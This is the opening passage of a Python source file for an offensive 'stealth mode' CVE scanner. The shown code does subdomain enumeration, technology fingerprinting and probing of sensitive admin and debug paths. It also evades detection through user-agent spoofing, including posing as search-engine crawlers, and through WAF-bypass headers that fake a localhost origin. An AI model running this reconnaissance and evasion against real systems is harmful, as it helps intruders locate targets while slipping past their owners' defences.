#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# =============================================================================
#  check.py — CVE Scanner v2.0 | Stealth Mode
#  200 CVEs | Python PoC (ExploitDB / GitHub) | Authorized Testing Only
# =============================================================================
#
#  LEGAL DISCLAIMER:
#  This tool is intended ONLY for authorized penetration testing, bug bounty
#  programs, and security research on systems you own or have explicit written
#  permission to test. Unauthorized use violates:
#    - UU ITE No.11/2008 jo UU No.19/2016 (Indonesia)
#    - Computer Fraud and Abuse Act (USA)
#    - Computer Misuse Act (UK)
#    - And equivalent laws worldwide.
#
#  The author(s) assume NO liability for misuse.
# =============================================================================

import argparse
import base64
import concurrent.futures
import hashlib
import json
import os
import random
import re
import socket
import ssl
import string
import struct
import sys
import time
import urllib.parse
import urllib.request
import warnings
from datetime import datetime
from typing import Dict, List, Optional, Tuple, Any

warnings.filterwarnings("ignore")

# ── Dependency check ──────────────────────────────────────────────────────────
try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[-] pip install requests")
    sys.exit(1)

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.text import Text
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn
    console = Console()
    RICH = True
except ImportError:
    RICH = False
    class Console:
        def print(self, *a, **k): print(*a)
    console = Console()

try:
    import colorama
    colorama.init(autoreset=True)
    RED    = colorama.Fore.RED
    GREEN  = colorama.Fore.GREEN
    YELLOW = colorama.Fore.YELLOW
    CYAN   = colorama.Fore.CYAN
    BLUE   = colorama.Fore.BLUE
    MAGENTA= colorama.Fore.MAGENTA
    WHITE  = colorama.Fore.WHITE
    RESET  = colorama.Style.RESET_ALL
    BOLD   = colorama.Style.BRIGHT
except ImportError:
    RED=GREEN=YELLOW=CYAN=BLUE=MAGENTA=WHITE=RESET=BOLD=""

# =============================================================================
#  BANNER & VERSION
# =============================================================================
VERSION = "2.0"
BANNER = (
    f"{CYAN}{BOLD}"
    "\n  ============================================================\n"
    "  ___  _   _ _____  ___ _  __  ____  __   __\n"
    r" / __|| | | | ____|| __| |/ / |  _ \ \ \ / /" + "\n"
    r"| |   | |_| |  _|  | _|| ' /  | |_) | \ V / " + "\n"
    r"| |___|  _  | |___ | |_| . \  |  __/   | |  " + "\n"
    r" \____|_| |_|_____||___|_|\_\ |_|      |_|  " + "\n"
    "  ============================================================\n"
    f"{RESET}"
    f"{WHITE}  CVE Scanner v{VERSION} | 200 CVEs | Stealth Mode{RESET}\n"
    f"{YELLOW}  Python PoC (ExploitDB/GitHub) | Authorized Use Only{RESET}\n"
)

# =============================================================================
#  GLOBAL CONFIG
# =============================================================================
STEALTH = {
    "min_delay"  : 1.5,
    "max_delay"  : 5.0,
    "jitter"     : 0.5,
    "max_workers": 3,
    "timeout"    : 15,
    "max_redirects": 5,
}

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14.1; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 YaBrowser/24.1.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36",
    "curl/7.88.1",
]

ACCEPT_HEADERS = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "application/json, text/plain, */*",
    "*/*",
]

ACCEPT_LANGS = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.9",
    "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
    "en-US,en;q=0.5",
]

# =============================================================================
#  CLASS: StealthSession
# =============================================================================
class StealthSession:
    """Wrapper requests dengan stealth: random delay, UA rotation, header jitter"""

    def __init__(self, timeout=15, verify=False):
        self.session      = requests.Session()
        self.timeout      = timeout
        self.verify       = verify
        self.min_delay    = STEALTH["min_delay"]
        self.max_delay    = STEALTH["max_delay"]
        self.jitter       = STEALTH["jitter"]
        self.last_request = 0
        self.session.verify = False

    def _wait(self):
        elapsed = time.time() - self.last_request
        delay   = random.uniform(self.min_delay, self.max_delay)
        delay  += random.uniform(-self.jitter, self.jitter)
        delay   = max(0.5, delay)
        if elapsed < delay:
            time.sleep(delay - elapsed)
        self.last_request = time.time()

    def _headers(self, extra=None):
        h = {
            "User-Agent"      : random.choice(USER_AGENTS),
            "Accept"          : random.choice(ACCEPT_HEADERS),
            "Accept-Language" : random.choice(ACCEPT_LANGS),
            "Accept-Encoding" : "gzip, deflate",
            "Connection"      : "close",
            "Cache-Control"   : random.choice(["no-cache", "max-age=0", ""]),
        }
        if extra:
            h.update(extra)
        # Remove empty values
        return {k: v for k, v in h.items() if v}

    def get(self, url, headers=None, **kwargs):
        self._wait()
        try:
            kwargs.setdefault("timeout", self.timeout)
            kwargs.setdefault("verify", self.verify)
            kwargs.setdefault("allow_redirects", True)
            return self.session.get(url, headers=self._headers(headers), **kwargs)
        except Exception:
            return None

    def post(self, url, headers=None, **kwargs):
        self._wait()
        try:
            kwargs.setdefault("timeout", self.timeout)
            kwargs.setdefault("verify", self.verify)
            return self.session.post(url, headers=self._headers(headers), **kwargs)
        except Exception:
            return None

    def put(self, url, headers=None, **kwargs):
        self._wait()
        try:
            kwargs.setdefault("timeout", self.timeout)
            kwargs.setdefault("verify", self.verify)
            return self.session.put(url, headers=self._headers(headers), **kwargs)
        except Exception:
            return None

    def patch(self, url, headers=None, **kwargs):
        self._wait()
        try:
            kwargs.setdefault("timeout", self.timeout)
            kwargs.setdefault("verify", self.verify)
            return self.session.patch(url, headers=self._headers(headers), **kwargs)
        except Exception:
            return None

    def options(self, url, headers=None, **kwargs):
        self._wait()
        try:
            kwargs.setdefault("timeout", self.timeout)
            kwargs.setdefault("verify", self.verify)
            return self.session.options(url, headers=self._headers(headers), **kwargs)
        except Exception:
            return None

    def raw_get(self, url, headers=None, **kwargs):
        """Get tanpa stealth delay — untuk baseline comparison"""
        try:
            kwargs.setdefault("timeout", self.timeout)
            kwargs.setdefault("verify", self.verify)
            return self.session.get(url, headers=self._headers(headers), **kwargs)
        except Exception:
            return None

# =============================================================================
#  CLASS: SubdomainEnumerator
# =============================================================================
class SubdomainEnumerator:
    """Passive subdomain enumeration dari crt.sh, hackertarget, rapiddns"""

    def __init__(self, session: StealthSession):
        self.session = session

    def from_crtsh(self, domain: str) -> List[str]:
        results = set()
        try:
            url = f"https://crt.sh/?q=%.{domain}&output=json"
            r   = self.session.get(url, headers={"Accept": "application/json"})
            if r and r.status_code == 200:
                data = r.json()
                for entry in data:
                    name = entry.get("name_value", "")
                    for sub in name.splitlines():
                        sub = sub.strip().lstrip("*.")
                        if sub.endswith(f".{domain}") or sub == domain:
                            results.add(sub.lower())
        except Exception:
            pass
        return list(results)

    def from_hackertarget(self, domain: str) -> List[str]:
        results = set()
        try:
            url = f"https://api.hackertarget.com/hostsearch/?q={domain}"
            r   = self.session.get(url)
            if r and r.status_code == 200 and "error" not in r.text.lower():
                for line in r.text.splitlines():
                    if "," in line:
                        sub = line.split(",")[0].strip().lower()
                        if sub.endswith(f".{domain}") or sub == domain:
                            results.add(sub)
        except Exception:
            pass
        return list(results)

    def from_rapiddns(self, domain: str) -> List[str]:
        results = set()
        try:
            url = f"https://rapiddns.io/subdomain/{domain}?full=1&down=1"
            r   = self.session.get(url)
            if r and r.status_code == 200:
                matches = re.findall(r'<td>([a-zA-Z0-9\-\.]+\.' + re.escape(domain) + r')</td>', r.text)
                for m in matches:
                    results.add(m.lower())
        except Exception:
            pass
        return list(results)

    def from_dnsdumpster(self, domain: str) -> List[str]:
        results = set()
        try:
            session = requests.Session()
            session.verify = False
            r1 = session.get("https://dnsdumpster.com/", timeout=10)
            csrf = ""
            if r1:
                m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r1.text)
                if m:
                    csrf = m.group(1)
            if csrf:
                r2 = session.post(
                    "https://dnsdumpster.com/",
                    data={"csrfmiddlewaretoken": csrf, "targetip": domain, "user": "free"},
                    headers={"Referer": "https://dnsdumpster.com/"},
                    timeout=15,
                )
                if r2:
                    matches = re.findall(r'([a-zA-Z0-9\-]+\.' + re.escape(domain) + r')', r2.text)
                    for m in matches:
                        results.add(m.lower())
        except Exception:
            pass
        return list(results)

    def enumerate(self, domain: str) -> List[str]:
        all_subs = set()
        all_subs.add(domain)

        cprint(f"[*] crt.sh ...", "cyan")
        subs = self.from_crtsh(domain)
        all_subs.update(subs)
        cprint(f"    └── {len(subs)} subdomains", "white")

        cprint(f"[*] hackertarget ...", "cyan")
        subs = self.from_hackertarget(domain)
        all_subs.update(subs)
        cprint(f"    └── {len(subs)} subdomains", "white")

        cprint(f"[*] rapiddns ...", "cyan")
        subs = self.from_rapiddns(domain)
        all_subs.update(subs)
        cprint(f"    └── {len(subs)} subdomains", "white")

        cprint(f"[*] dnsdumpster ...", "cyan")
        subs = self.from_dnsdumpster(domain)
        all_subs.update(subs)
        cprint(f"    └── {len(subs)} subdomains", "white")

        return sorted(list(all_subs))

# =============================================================================
#  CLASS: LiveHostChecker
# =============================================================================
class LiveHostChecker:
    """Check apakah host alive via HTTP/HTTPS"""

    def __init__(self, session: StealthSession, timeout=10):
        self.session = session
        self.timeout = timeout

    def check(self, host: str) -> Optional[Dict]:
        for scheme in ["https", "http"]:
            url = f"{scheme}://{host}"
            try:
                r = self.session.get(url, allow_redirects=True)
                if r is None:
                    continue
                title = ""
                m = re.search(r"<title[^>]*>(.*?)</title>", r.text, re.IGNORECASE | re.DOTALL)
                if m:
                    title = m.group(1).strip()[:100]
                server = r.headers.get("Server", "")
                powered = r.headers.get("X-Powered-By", "")
                return {
                    "host"   : host,
                    "url"    : r.url,
                    "scheme" : scheme,
                    "status" : r.status_code,
                    "title"  : title,
                    "server" : server,
                    "powered": powered,
                    "headers": dict(r.headers),
                    "body"   : r.text[:5000],
                    "alive"  : True,
                }
            except Exception:
                continue
        return None

    def check_all(self, hosts: List[str]) -> List[Dict]:
        alive = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=STEALTH["max_workers"]) as ex:
            futures = {ex.submit(self.check, h): h for h in hosts}
            for f in concurrent.futures.as_completed(futures):
                result = f.result()
                if result:
                    alive.append(result)
                    cprint(f"  [+] ALIVE {result['url']} [{result['status']}] — {result['title'][:50]}", "green")
        return alive

# =============================================================================
#  CLASS: Fingerprinter
# =============================================================================
class Fingerprinter:
    """Deteksi tech stack dan versi dari response"""

    def __init__(self, session: StealthSession):
        self.session = session

    def detect_wordpress(self, host_info: Dict) -> Optional[Dict]:
        url  = host_info["url"]
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})

        indicators = [
            "/wp-content/" in body,
            "/wp-includes/" in body,
            "wp-login" in body,
            "WordPress" in body,
            "wordpress" in body.lower(),
        ]
        if not any(indicators):
            r = self.session.get(f"{url}/wp-login.php")
            if r and ("wp-login" in r.text or "WordPress" in r.text):
                indicators.append(True)

        if not any(indicators):
            return None

        version = None
        m = re.search(r'<meta name="generator" content="WordPress ([0-9.]+)"', body)
        if m:
            version = m.group(1)
        if not version:
            r2 = self.session.get(f"{url}/readme.html")
            if r2:
                m2 = re.search(r'Version ([0-9.]+)', r2.text)
                if m2:
                    version = m2.group(1)
        return {"tech": "wordpress", "version": version}

    def detect_laravel(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        powered = host_info.get("powered", "")
        url  = host_info["url"]

        indicators = [
            "laravel_session" in str(hdrs.get("Set-Cookie", "")),
            "Laravel" in body,
            "XSRF-TOKEN" in str(hdrs.get("Set-Cookie", "")),
            "laravel" in body.lower(),
        ]
        if any(indicators):
            version = None
            m = re.search(r'"laravel/framework"[:\s]+"[^"]*([0-9]+\.[0-9]+)', body)
            if m:
                version = m.group(1)
            return {"tech": "laravel", "version": version}
        return None

    def detect_symfony(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "symfony" in body.lower(),
            "sf_redirect" in str(hdrs),
            "Symfony" in body,
            "x-debug-token" in str(hdrs).lower(),
        ]
        if any(indicators):
            version = None
            m = re.search(r'Symfony[/ ]([0-9]+\.[0-9]+)', body, re.IGNORECASE)
            if m:
                version = m.group(1)
            return {"tech": "symfony", "version": version}
        return None

    def detect_nextjs(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "x-nextjs-cache" in str(hdrs).lower(),
            "x-powered-by" in str(hdrs).lower() and "Next.js" in str(hdrs.get("X-Powered-By", "")),
            "/_next/static/" in body,
            "__NEXT_DATA__" in body,
            "next/dist" in body,
        ]
        if any(indicators):
            version = None
            m = re.search(r'"version":"([0-9.]+)"', body)
            if m:
                version = m.group(1)
            v2 = hdrs.get("X-Powered-By", "")
            if "Next.js" in v2:
                m2 = re.search(r'Next\.js ([0-9.]+)', v2)
                if m2:
                    version = m2.group(1)
            return {"tech": "nextjs", "version": version}
        return None

    def detect_php(self, host_info: Dict) -> Optional[Dict]:
        hdrs = host_info.get("headers", {})
        powered = hdrs.get("X-Powered-By", "")
        server  = hdrs.get("Server", "")
        url     = host_info["url"]

        if "PHP" in powered:
            version = None
            m = re.search(r'PHP/([0-9.]+)', powered)
            if m:
                version = m.group(1)
            return {"tech": "php", "version": version}
        if "PHP" in server:
            return {"tech": "php", "version": None}

        # Check phpinfo / common paths
        for path in ["/phpinfo.php", "/info.php", "/php.php"]:
            r = self.session.get(f"{url}{path}")
            if r and "phpinfo()" in r.text:
                version = None
                m = re.search(r'PHP Version ([0-9.]+)', r.text)
                if m:
                    version = m.group(1)
                return {"tech": "php", "version": version}
        return None

    def detect_drupal(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "Drupal.settings" in body,
            "/sites/default/files" in body,
            "/misc/drupal.js" in body,
            "drupal" in body.lower(),
            "X-Generator" in hdrs and "Drupal" in hdrs.get("X-Generator", ""),
            "X-Drupal-Cache" in hdrs,
        ]
        if any(indicators):
            version = None
            m = re.search(r'Drupal ([0-9.]+)', body)
            if m:
                version = m.group(1)
            return {"tech": "drupal", "version": version}
        return None

    def detect_joomla(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        url  = host_info["url"]

        indicators = [
            "/components/com_" in body,
            "joomla" in body.lower(),
            "/media/jui/" in body,
        ]
        if any(indicators):
            version = None
            r = self.session.get(f"{url}/administrator/manifests/files/joomla.xml")
            if r:
                m = re.search(r"<version>([0-9.]+)</version>", r.text)
                if m:
                    version = m.group(1)
            return {"tech": "joomla", "version": version}
        return None

    def detect_django(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})

        indicators = [
            "csrftoken" in str(hdrs.get("Set-Cookie", "")),
            "Django" in body,
            "django" in body.lower(),
            "wsgi.errors" in body,
            "django.core" in body,
        ]
        if any(indicators):
            return {"tech": "django", "version": None}
        return None

    def detect_spring(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "Spring" in body,
            "springframework" in body,
            "whitelabel error page" in body.lower(),
        ]
        # Check actuator
        for path in ["/actuator", "/actuator/health", "/actuator/env"]:
            r = self.session.get(f"{url}{path}")
            if r and r.status_code == 200 and ("status" in r.text or "UP" in r.text):
                indicators.append(True)
                break

        if any(indicators):
            return {"tech": "spring", "version": None}
        return None

    def detect_jenkins(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "Jenkins" in body,
            "X-Jenkins" in hdrs,
            "hudson" in body.lower(),
            "jenkins" in body.lower(),
        ]
        if not any(indicators):
            r = self.session.get(f"{url}/login?from=%2F")
            if r and "Jenkins" in r.text:
                indicators.append(True)

        if any(indicators):
            version = hdrs.get("X-Jenkins", None)
            if not version:
                m = re.search(r'Jenkins ver\. ([0-9.]+)', body)
                if m:
                    version = m.group(1)
            return {"tech": "jenkins", "version": version}
        return None

    def detect_gitlab(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "GitLab" in body,
            "gitlab" in body.lower(),
            "_gitlab_session" in str(hdrs.get("Set-Cookie", "")),
        ]
        if any(indicators):
            version = None
            m = re.search(r'GitLab[/ ]+([0-9.]+)', body)
            if m:
                version = m.group(1)
            # Try API
            r2 = self.session.get(f"{url}/api/v4/version")
            if r2 and r2.status_code == 200:
                try:
                    data = r2.json()
                    version = data.get("version")
                except Exception:
                    pass
            return {"tech": "gitlab", "version": version}
        return None

    def detect_confluence(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        url  = host_info["url"]

        indicators = [
            "Confluence" in body,
            "confluence" in body.lower(),
            "ajs-version-number" in body,
            "/confluence" in url,
        ]
        if not any(indicators):
            r = self.session.get(f"{url}/login.action")
            if r and "Confluence" in r.text:
                indicators.append(True)
        if any(indicators):
            version = None
            m = re.search(r'ajs-version-number" content="([0-9.]+)"', body)
            if m:
                version = m.group(1)
            return {"tech": "confluence", "version": version}
        return None

    def detect_jira(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        url  = host_info["url"]

        indicators = ["Jira" in body, "jira" in body.lower(), "atlassian.jira" in body]
        if not any(indicators):
            r = self.session.get(f"{url}/login.jsp")
            if r and "Jira" in r.text:
                indicators.append(True)
        if any(indicators):
            version = None
            m = re.search(r'Jira[/ ]+([0-9.]+)', body)
            if m:
                version = m.group(1)
            return {"tech": "jira", "version": version}
        return None

    def detect_apache(self, host_info: Dict) -> Optional[Dict]:
        server = host_info.get("server", "")
        powered = host_info.get("powered", "")
        if "Apache" in server:
            version = None
            m = re.search(r'Apache/([0-9.]+)', server)
            if m:
                version = m.group(1)
            return {"tech": "apache", "version": version}
        return None

    def detect_tomcat(self, host_info: Dict) -> Optional[Dict]:
        body   = host_info.get("body", "")
        server = host_info.get("server", "")
        url    = host_info["url"]

        indicators = [
            "Tomcat" in server,
            "Apache Tomcat" in body,
            "tomcat" in body.lower(),
        ]
        if not any(indicators):
            for path in ["/manager/html", "/host-manager/html"]:
                r = self.session.get(f"{url}{path}")
                if r and "Tomcat" in r.text:
                    indicators.append(True)
                    break
        if any(indicators):
            version = None
            m = re.search(r'Apache Tomcat[/ ]+([0-9.]+)', body + server)
            if m:
                version = m.group(1)
            return {"tech": "tomcat", "version": version}
        return None

    def detect_teamcity(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        url  = host_info["url"]

        indicators = ["TeamCity" in body, "teamcity" in body.lower()]
        if not any(indicators):
            r = self.session.get(f"{url}/login.html")
            if r and "TeamCity" in r.text:
                indicators.append(True)
        if any(indicators):
            version = None
            m = re.search(r'TeamCity[/ ]+([0-9.]+)', body)
            if m:
                version = m.group(1)
            return {"tech": "teamcity", "version": version}
        return None

    def detect_ofbiz(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        url  = host_info["url"]
        indicators = ["OFBiz" in body, "ofbiz" in body.lower(), "Apache OFBiz" in body]
        if any(indicators):
            return {"tech": "ofbiz", "version": None}
        return None

    def detect_grafana(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        url  = host_info["url"]
        indicators = ["Grafana" in body, "grafana" in body.lower(), "/grafana/" in url]
        if any(indicators):
            version = None
            r = self.session.get(f"{url}/api/health")
            if r:
                try:
                    data = r.json()
                    version = data.get("version")
                except Exception:
                    pass
            return {"tech": "grafana", "version": version}
        return None

    def detect_fortinet(self, host_info: Dict) -> Optional[Dict]:
        body   = host_info.get("body", "")
        hdrs   = host_info.get("headers", {})
        server = host_info.get("server", "")
        indicators = [
            "FortiOS" in body, "fortigate" in body.lower(),
            "Forti" in server, "APSCOOKIE_" in str(hdrs.get("Set-Cookie", "")),
        ]
        if any(indicators):
            return {"tech": "fortinet", "version": None}
        return None

    def detect_ivanti(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        indicators = ["Ivanti" in body, "Pulse Secure" in body, "ivanti" in body.lower()]
        if any(indicators):
            return {"tech": "ivanti", "version": None}
        return None

    def detect_crushftp(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        indicators = ["CrushFTP" in body, "crushftp" in body.lower()]
        if any(indicators):
            version = None
            m = re.search(r'CrushFTP[/ ]+([0-9.]+)', body)
            if m:
                version = m.group(1)
            return {"tech": "crushftp", "version": version}
        return None

    def detect_nginx(self, host_info: Dict) -> Optional[Dict]:
        server = host_info.get("server", "")
        if "nginx" in server.lower():
            version = None
            m = re.search(r'nginx/([0-9.]+)', server, re.IGNORECASE)
            if m:
                version = m.group(1)
            return {"tech": "nginx", "version": version}
        return None

    def detect_vite(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        url  = host_info["url"]
        indicators = ["/@vite/" in body, "vite" in body.lower() and "__vite" in body]
        if not any(indicators):
            r = self.session.get(f"{url}/@vite/client")
            if r and r.status_code == 200 and "vite" in r.text.lower():
                indicators.append(True)
        if any(indicators):
            return {"tech": "vite", "version": None}
        return None

    def detect_codeigniter(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        indicators = [
            "ci_session" in str(hdrs.get("Set-Cookie", "")),
            "CodeIgniter" in body,
            "codeigniter" in body.lower(),
        ]
        if any(indicators):
            return {"tech": "codeigniter", "version": None}
        return None

    def detect_yii(self, host_info: Dict) -> Optional[Dict]:
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        indicators = [
            "_csrf" in str(hdrs.get("Set-Cookie", "")),
            "PHPSESSID" in str(hdrs.get("Set-Cookie", "")) and "Yii" in body,
            "yii" in body.lower(),
        ]
        if any(indicators):
            return {"tech": "yii", "version": None}
        return None

    def detect_struts(self, host_info: Dict) -> Optional[Dict]:
        url  = host_info["url"]
        body = host_info.get("body", "")
        # Check for .action, .do extensions
        indicators = [
            ".action" in url or ".action" in body,
            "struts" in body.lower(),
            "/struts/" in body,
        ]
        if any(indicators):
            return {"tech": "struts", "version": None}
        return None

    def detect_node(self, host_info: Dict) -> Optional[Dict]:
        hdrs = host_info.get("headers", {})
        powered = hdrs.get("X-Powered-By", "")
        if "Express" in powered or "Node" in powered:
            return {"tech": "nodejs", "version": None}
        return None

    def fingerprint_all(self, host_info: Dict) -> Dict:
        tech_stack = {}
        detectors = [
            ("wordpress",  self.detect_wordpress),
            ("laravel",    self.detect_laravel),
            ("symfony",    self.detect_symfony),
            ("nextjs",     self.detect_nextjs),
            ("php",        self.detect_php),
            ("drupal",     self.detect_drupal),
            ("joomla",     self.detect_joomla),
            ("django",     self.detect_django),
            ("spring",     self.detect_spring),
            ("jenkins",    self.detect_jenkins),
            ("gitlab",     self.detect_gitlab),
            ("confluence", self.detect_confluence),
            ("jira",       self.detect_jira),
            ("apache",     self.detect_apache),
            ("tomcat",     self.detect_tomcat),
            ("teamcity",   self.detect_teamcity),
            ("ofbiz",      self.detect_ofbiz),
            ("grafana",    self.detect_grafana),
            ("fortinet",   self.detect_fortinet),
            ("ivanti",     self.detect_ivanti),
            ("crushftp",   self.detect_crushftp),
            ("nginx",      self.detect_nginx),
            ("vite",       self.detect_vite),
            ("codeigniter",self.detect_codeigniter),
            ("yii",        self.detect_yii),
            ("struts",     self.detect_struts),
            ("nodejs",     self.detect_node),
        ]
        for name, fn in detectors:
            try:
                result = fn(host_info)
                if result:
                    tech_stack[name] = result
            except Exception:
                pass
        return tech_stack

# =============================================================================
#  CLASS: WAFDetector
# =============================================================================
class WAFDetector:
    """Deteksi WAF dan generate bypass headers"""

    WAF_SIGNATURES = {
        "cloudflare": {
            "headers": ["cf-ray", "cf-cache-status", "__cfduid", "cf-request-id"],
            "body"   : ["cloudflare", "Attention Required!", "Ray ID"],
            "server" : ["cloudflare"],
        },
        "akamai": {
            "headers": ["x-check-cacheable", "akamai-origin-hop"],
            "body"   : ["The requested URL was rejected", "Reference"],
            "server" : ["AkamaiGHost", "AkamaiNetStorage"],
        },
        "sucuri": {
            "headers": ["x-sucuri-id", "x-sucuri-cache"],
            "body"   : ["Access Denied - Sucuri Website Firewall"],
            "server" : ["Sucuri/Cloudproxy"],
        },
        "modsecurity": {
            "headers": [],
            "body"   : ["ModSecurity", "This error was generated by Mod_Security", "NOYB"],
            "server" : ["mod_security", "Mod_Security"],
        },
        "imperva": {
            "headers": ["x-iinfo", "x-cdn"],
            "body"   : ["Incapsula incident", "_Incapsula_Resource"],
            "server" : ["Imperva"],
        },
        "f5_bigip": {
            "headers": ["x-cnection", "bigipserver"],
            "body"   : ["The requested URL was rejected"],
            "server" : ["BigIP"],
        },
        "barracuda": {
            "headers": ["barra_counter_session"],
            "body"   : ["barracuda", "Barracuda Web Application Firewall"],
            "server" : [],
        },
        "aws_waf": {
            "headers": ["x-amzn-requestid", "x-amz-cf-id"],
            "body"   : ["Request blocked"],
            "server" : [],
        },
    }

    def detect(self, host_info: Dict, response=None) -> Optional[str]:
        hdrs   = {k.lower(): v.lower() for k, v in host_info.get("headers", {}).items()}
        body   = host_info.get("body", "").lower()
        server = host_info.get("server", "").lower()

        for waf_name, sigs in self.WAF_SIGNATURES.items():
            for h in sigs["headers"]:
                if h in hdrs:
                    return waf_name
            for b in sigs["body"]:
                if b.lower() in body:
                    return waf_name
            for s in sigs["server"]:
                if s.lower() in server:
                    return waf_name
        return None

    def get_bypass_headers(self, waf: Optional[str]) -> Dict:
        """Return header bypass untuk WAF yang terdeteksi"""
        base = {
            "X-Forwarded-For"    : f"127.0.0.1, {self._rand_ip()}",
            "X-Real-IP"          : "127.0.0.1",
            "X-Originating-IP"   : "127.0.0.1",
            "X-Remote-IP"        : "127.0.0.1",
            "X-Remote-Addr"      : "127.0.0.1",
            "X-Client-IP"        : "127.0.0.1",
            "X-Host"             : "127.0.0.1",
            "X-Forwarded-Host"   : "localhost",
            "X-Custom-IP-Authorization": "127.0.0.1",
        }
        if waf == "cloudflare":
            base.update({
                "CF-Connecting-IP": "127.0.0.1",
                "CF-IPCountry"    : "US",
            })
        elif waf == "akamai":
            base.update({
                "True-Client-IP": "127.0.0.1",
                "Pragma"        : "akamai-x-cache-on",
            })
        elif waf == "sucuri":
            base.update({
                "X-Sucuri-Client-IP": "127.0.0.1",
            })
        return base

    def _rand_ip(self):
        return ".".join(str(random.randint(1, 254)) for _ in range(4))

    def encode_bypass(self, payload: str, technique: str = "url") -> str:
        """Encode payload untuk bypass WAF"""
        if technique == "url":
            return urllib.parse.quote(payload)
        elif technique == "double_url":
            return urllib.parse.quote(urllib.parse.quote(payload))
        elif technique == "html_entity":
            return payload.replace("<", "&lt;").replace(">", "&gt;")
        elif technique == "unicode":
            return payload.replace("/", "%2f").replace(".", "%2e")
        elif technique == "case":
            return "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(payload))
        return payload

# =============================================================================
#  UTILITY FUNCTIONS
# =============================================================================
def cprint(msg: str, color: str = "white", bold: bool = False):
    """Color print helper"""
    colors_map = {
        "red"    : RED,
        "green"  : GREEN,
        "yellow" : YELLOW,
        "cyan"   : CYAN,
        "blue"   : BLUE,
        "magenta": MAGENTA,
        "white"  : WHITE,
    }
    c = colors_map.get(color, "")
    b = BOLD if bold else ""
    print(f"{b}{c}{msg}{RESET}")

def canary() -> str:
    """Generate unique canary string"""
    return "chk" + hashlib.md5(str(time.time()).encode() + os.urandom(4)).hexdigest()[:12]

def make_finding(cve_id, severity, tech, desc, host, evidence, validated=False, method="detect"):
    return {
        "cve"      : cve_id,
        "severity" : severity,
        "tech"     : tech,
        "desc"     : desc,
        "host"     : host,
        "evidence" : evidence[:500] if evidence else "",
